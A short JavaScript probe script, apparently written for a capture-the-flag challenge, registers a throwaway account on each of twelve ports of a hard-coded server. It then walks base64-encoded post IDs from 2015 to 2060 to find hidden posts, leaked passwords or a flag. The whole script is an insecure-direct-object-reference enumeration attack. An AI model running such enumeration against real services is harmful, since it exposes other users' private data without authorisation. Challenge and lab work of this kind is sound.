// probe53: 逐个实例抓 2026 号帖 + 扫描 2015..2060，看是否有实例数据不同（泄露密码/后段 flag）
const HOST = '110.42.47.164';
const PORTS = [32042, 32044, 32046, 32052, 32056, 32062, 32071, 32073, 32074, 32078, 32088, 32097];
const PWD = 'Passw0rd!';

const b64 = (s) => Buffer.from(String(s)).toString('base64');

async function getSid(port) {
  const u = 'p' + Math.random().toString(36).slice(2, 8);
  const r = await fetch(`http://${HOST}:${port}/api/register`, {
    method: 'POST', headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ username: u, password: PWD }),
  });
  const sc = r.headers.get('set-cookie') || '';
  return (sc.match(/sid=([0-9a-f]+)/) || [])[1];
}

async function post(port, sid, id) {
  const r = await fetch(`http://${HOST}:${port}/api/posts?page_id=${encodeURIComponent(b64(String(id)))}`, {
    headers: { cookie: 'sid=' + sid },
  });
  const t = await r.text();
  if (r.status !== 200) return null;
  try { return JSON.parse(t); } catch { return { raw: t }; }
}

for (const port of PORTS) {
  const sid = await getSid(port);
  if (!sid) { console.log(port, 'no sid'); continue; }
  const p2026 = await post(port, sid, 2026);
  const extra = [];
  for (let id = 2015; id <= 2060; id++) {
    if (id === 2026) continue;
    const p = await post(port, sid, id);
    if (p && id > 2026) extra.push(id + ':' + JSON.stringify(p).slice(0, 120));
  }
  console.log(`\n=== ${port}  post2026 = ${JSON.stringify(p2026)}`);
  if (extra.length) console.log('   id>2026 命中:', extra.join('\n   '));
}
